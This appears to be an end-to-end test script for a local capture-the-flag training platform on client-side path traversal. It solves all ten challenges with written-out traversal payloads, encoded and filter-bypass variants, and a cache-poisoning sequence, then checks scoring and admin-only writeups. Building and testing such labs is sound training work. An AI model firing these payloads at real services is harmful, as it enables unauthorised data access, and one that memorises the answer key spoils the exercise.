'use strict';
setTimeout(() => { console.log('WATCHDOG'); process.exit(2); }, 12000);
process.on('unhandledRejection', (e) => { console.log('UNHANDLED', e); process.exit(3); });
process.env.CSPT_DB = '/tmp/cspt-e2e.db';
const fs = require('fs');
['', '-wal', '-shm'].forEach((s) => { try { fs.unlinkSync('/tmp/cspt-e2e.db' + s); } catch {} });

const http = require('http');
const D = require('./server/db');
D.createUser('admin', 'admin12345', 1);
process.env.PORT = '34568';
require('./server/index.js');

const BASE = 'http://localhost:34568';
let JAR = '';
function req(method, path, body) {
  return new Promise((resolve, reject) => {
    const data = body ? JSON.stringify(body) : null;
    const u = new URL(BASE + path);
    const headers = { 'Content-Type': 'application/json' };
    if (JAR) headers['Cookie'] = JAR;
    if (data) headers['Content-Length'] = Buffer.byteLength(data);
    const r = http.request({ method, hostname: u.hostname, port: u.port, path: u.pathname + u.search, headers }, (res) => {
      let buf = ''; res.on('data', (c) => (buf += c));
      res.on('end', () => {
        if (res.headers['set-cookie']) JAR = res.headers['set-cookie'][0].split(';')[0];
        let j = null; try { j = JSON.parse(buf); } catch {}
        resolve({ status: res.statusCode, data: j, raw: buf });
      });
    });
    r.on('error', reject); if (data) r.write(data); r.end();
  });
}
let pass = 0, fail = 0;
const ok = (n, c, x) => { if (c) { pass++; console.log('  PASS', n); } else { fail++; console.log('  FAIL', n, x ? JSON.stringify(x).slice(0, 200) : ''); } };

// Full exploit walkthrough: solve all 10 flags via genuine traversal, exactly as a user would.
const SOLUTIONS = [
  ['hd-1', '/api/helpdesk/tickets/../config/internal', (j) => j.flag],
  ['hd-2', '/api/helpdesk/search/..%2f..%2faudit%2fsecret', (j) => j.flag],
  ['hd-3', '/api/helpdesk/notes/....//....//admin//notes', (j) => j.flag],
  ['sf-1', '/api/shop/reviews/../internal/orders/1001', (j) => j.flag],
  ['sf-2', '/api/shop/reviews/../internal/draft/preview', (j) => (j.body.match(/CSPT\{[^}]+\}/) || [])[0]],
  ['sf-3', '/api/shop/avatar/proxy/../../internal/session/rotate/1001', (j) => j.token],
  ['mh-1', '/api/metrics/widget/../internal/metadata/latest', (j) => j.flag],
  ['cdn-1', null, null], // special two-step below
  ['bp-1', '/api/bank/profile/../internal/transfer/confirm', (j) => j.flag, 'POST'],
  ['gw-1', '/api/gw/route/../internal/services/vault', (j) => j.flag],
];

(async () => {
  await new Promise((r) => setTimeout(r, 500));
  console.log('\n[E2E] register + initial state');
  let r = await req('POST', '/auth/register', { username: 'op_e2e', password: 'pass123' });
  ok('register', r.status === 200 && JAR.includes('cspt_sid'), r.data);
  r = await req('GET', '/auth/me');
  ok('me reflects session', r.data?.user?.username === 'op_e2e', r.data);

  console.log('\n[E2E] solve every flag through real exploitation');
  for (const [id, path, extract, method] of SOLUTIONS) {
    let flag;
    if (id === 'cdn-1') {
      // Browser collapses the path; ?key survives. Mirror that exactly.
      await req('GET', '/api/cache/asset/private/report?key=banner');   // poison (post-collapse path)
      const read = await req('GET', '/api/cache/asset/public/banner?key=banner'); // read poisoned
      flag = read.data?.body?.flag;
    } else {
      const ex = await req(method || 'GET', path);
      flag = extract(ex.data);
    }
    ok(`exploit ${id} yields flag`, !!flag && flag.startsWith('CSPT{'), { flag });
    // gating: ensure unlocked before submit (solve order respects tiers since we do easy->hard)
    const sub = await req('POST', '/api2/submit/' + id, { flag });
    ok(`submit ${id}`, sub.data?.correct === true, sub.data);
  }

  console.log('\n[E2E] final profile + leaderboard');
  r = await req('GET', '/api2/profile');
  ok('100% completion', r.data?.completion === 100 && r.data?.solvedCount === 10, r.data);
  const totalPts = r.data.score;
  ok('score = sum of all points (2600)', totalPts === 2600, { totalPts });
  r = await req('GET', '/api2/leaderboard');
  const me = r.data.leaderboard.find((u) => u.username === 'op_e2e');
  ok('leaderboard rank present', me && me.score === 2600, me);

  console.log('\n[E2E] CTF: no public writeups; private writeups are admin-only');
  r = await req('GET', '/api2/challenge/sf-3');
  ok('solved challenge exposes no writeup to players', r.data?.solved === true && r.data?.writeup === undefined, { keys: Object.keys(r.data || {}) });
  ok('challenge detail exposes no flag/hints', r.data?.flag === undefined && r.data?.hints === undefined, { keys: Object.keys(r.data || {}) });
  // player cannot read admin writeups
  r = await req('GET', '/api2/admin/writeups');
  ok('player blocked from admin writeups', r.status === 403, r.status);
  // admin can
  const al = await req('POST', '/auth/login', { username: 'admin', password: 'admin12345' });
  // (login swaps the JAR cookie to admin)
  r = await req('GET', '/api2/admin/writeups');
  ok('admin reads 10 private writeups with references', (r.data?.writeups || []).length === 10
     && (r.data.writeups[0].privateWriteup?.references || []).length > 0, { n: r.data?.writeups?.length });

  console.log(`\nRESULT: ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})();
